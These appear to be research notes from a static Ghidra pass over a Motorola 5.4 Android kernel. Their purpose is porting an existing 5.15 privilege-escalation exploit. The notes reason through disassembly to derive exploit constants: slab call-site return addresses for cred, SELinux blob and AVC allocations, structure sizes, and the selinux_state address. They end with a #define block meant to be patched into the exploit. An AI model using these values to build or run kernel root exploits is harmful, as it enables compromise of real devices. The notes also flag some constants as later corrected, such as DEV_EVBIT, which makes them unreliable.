# Static decompilation notes (historical, sanitized)

> Early offline notes from Ghidra before the runtime work. Several constants here
> were later corrected: most importantly `DEV_EVBIT` is `0x28`, not `0x30`, and
> the final report is authoritative. Local paths are sanitized.

# Ghidra pass — Moto `fogo` 5.4.295 kernel

Date: 2026-12-18. Ghidra 12.2, JDK 25. This pass used a **copy** of the
analyzed project at `ghidra-work/moto_decomp.rep`; the open GUI at
`<local>\moto_decomp.*` was not modified or driven.

## Working automation

- `QueryKernel.java` — exact-symbol lookup, direct-call enumeration,
  `~substring` symbol search, `@hex` reference lookup, `+name` full
  disassembly.
- `DecompileKernel.java` — Ghidra decompiler output for named functions.
- `ReadKernelData.java` — initialized 32/64-bit words at symbolized addresses.
- `analyzeHeadless.bat <workspace>\ghidra-work moto_decomp -process
  kernel-symbolized.elf -noanalysis -readOnly -scriptPath <workspace>\ghidra-work
  -postScript QueryKernel.java ...`
- Headless settings needed redirection under this session's sandbox:
  `APPDATA=<workspace>\ghidra-appdata`,
  `LOCALAPPDATA=<workspace>\ghidra-localappdata`,
  `JAVA_HOME=C:\Program Files\Eclipse Adoptium\jdk-25.0.5.10002-hotspot`.
- Raw console logs: `ghidra-query*.log`, `ghidra-decomp-*.log`;
  extracted results: `ghidra-summary*.txt`, `ghidra-full-*.txt`.

## Corrections to the earlier handoff

### `sizeof(task_struct)` was wrong

The earlier `0xcc0` came from `dup_task_struct`:

```
mov w1,#0xcc0
mov x0,x8
bl kmem_cache_alloc
```

`kmem_cache_alloc(struct kmem_cache *s, gfp_t flags)` takes only two
arguments: **`w1` is GFP flags, not a size**. `0xcc0` is therefore not the
size of `task_struct`.

Ghidra's decompile of `fork_init` shows the actual cache creation:

```
task_struct_cachep = kmem_cache_create_usercopy(
    "task_struct", 0xf80, 0x40, 0x4040000, 0xbd0, 0x220, 0);
```

`arch_dup_task_struct` independently has `memcpy(dst, src, 0xf80)`.

**Correct value: `sizeof(task_struct) = 0xf80` (3968 bytes).**

This does not affect `sizeof(input_dev)`: `input_allocate_device` calls
the three-argument `kmem_cache_alloc_trace(cache, flags, size)` with
`w1=0xdc0` (flags) and **`w2=0x618` (size)**. Nor does it affect
`sizeof(struct cred)`: `cred_init` passes `w1=0xa8` to
`kmem_cache_create_usercopy`, and `prepare_creds` copies `0xa8` bytes.

## Constants derived this pass

### `CRED_SITE_LOW21 = 0x100f5c`

From `prepare_creds` (`0xffffffc010300f38`):

```
0xffffffc010300f54  mov w1, #0xcc0        ; GFP flags again, not size
0xffffffc010300f58  bl  kmem_cache_alloc  ; 0xffffffc0104d5b9c
0xffffffc010300f5c  mov x19, x0
```

**Important:** the tracepoint records the return PC. The working 5.15
exploit's AVC comment makes the convention explicit ("kmem_cache_alloc
returns at ...; so the call-site low21 is ..."). `kmem_cache_alloc`
saves `x30` at entry (`mov x19,x30` at `0xffffffc0104d5bc4`) and passes
that saved value as the third argument to `___slab_alloc`
(`mov x2,x19` at `0xffffffc0104d5ec8`). Therefore mask the **next**
instruction (`0xffffffc010300f5c`), not the BL itself.

`0xffffffc010300f5c & 0x1fffff = 0x100f5c`

Set `CRED_REQ = 0xa8` as before.

### `BLOB_SITE_LOW21 = 0xa3f60` (Ghidra-derived; runtime check still nice)

Ghidra's decompile of `security_prepare_creds` (`0xffffffc0106e8e1c`)
shows the generic LSM cred-blob allocation:

```
lVar2 = kzalloc((long)blob_sizes_0, param_3);
*(long *)(param_1 + 0x78) = lVar2;
```

The call is at `0xffffffc0106e8e54`, but it targets a compiler-generated
`kzalloc` clone at `0xffffffc0100a3f4c`:

```
0xffffffc0100a3f58  orr  w1,w1,#0x100
0xffffffc0100a3f5c  bl   __kmalloc
0xffffffc0100a3f60  ...
```

`__kmalloc` captures its incoming `x30` into `x21`
(`0xffffffc0104d801c`) and later passes that value in `x2` to
`___slab_alloc` (`0xffffffc0104d8358`). The recorded site is therefore
the return address inside the `kzalloc` clone, not `security_prepare_creds`
itself:

`0xffffffc0100a3f60 & 0x1fffff = 0xa3f60`

Blob sizing: the static `blob_sizes.0` at `0xffffffc012131dc8` reads 0
before boot; `selinux_blob_sizes` at `0xffffffc012131de4` starts with
`0x18` (24), which is the SELinux cred-blob size. The exploit's existing
`BLOB_REQ_MIN=24`, `BLOB_REQ_MAX=32` covers it. This site and runtime
size should be confirmed by draining a trace on-device before treating
the trace pairing as proven.

### `AVC_SITE_LOW21 = 0xef924`

From `avc_alloc_node` (`0xffffffc0106ef8e8`):

```
0xffffffc0106ef918  mov w1,#0x2900
0xffffffc0106ef91c  mov x0,x8
0xffffffc0106ef920  bl  kmem_cache_alloc  ; 0xffffffc0104d5b9c
0xffffffc0106ef924  stur x0,[x29,#-0x8]
```

Return PC low21: `0xffffffc0106ef924 & 0x1fffff = 0xef924`.
(The 5.15 constant `0xaca00` is likewise the return-address low21.)

### `selinux_state = 0xffffffc0128a2000`

From the Ghidra symbol table. The 5.15 `exp.c` comment says its current
AVC route avoids writing `selinux_state`; this address is available if
needed for analysis or a different approach.

## Updated constants for the first 5.4 port cut

```c
#define DEV_EVBIT        48      // 0x30
#define DEV_SWBIT        200     // 0xc8
#define DEV_SW           464     // 0x1d0
#define DEV_NUM_VALS     1512    // 0x5e8
#define DEV_MAX_VALS     1516    // 0x5ec
#define DEV_VALS         1520    // 0x5f0
#define SIZEOF_INPUT_DEV 0x618
#define SIZEOF_TASK_STRUCT 0xf80 // corrected; was incorrectly 0xcc0
#define CRED_REQ         0xa8
#define CRED_SITE_LOW21  0x100f5c
#define BLOB_SITE_LOW21  0xa3f60   // verify on-device
#define BLOB_REQ_MIN     24
#define BLOB_REQ_MAX     32
#define AVC_SITE_LOW21   0xef924
```

## What this unblocks

The five TODO constants from the handoff now have values. Next is to apply
the offsets to a **copy** of the 5.15 exploit source, audit the remaining
hard-coded 5.15 kernel addresses/field offsets (the 60 KB exploit contains
more than the cred/input constants), cross-check the ones reachable from
the 5.4 ELF, then build and test only on a spare device. No device was
attached over adb at the time of this pass, so the runtime trace pairing
was not exercised.
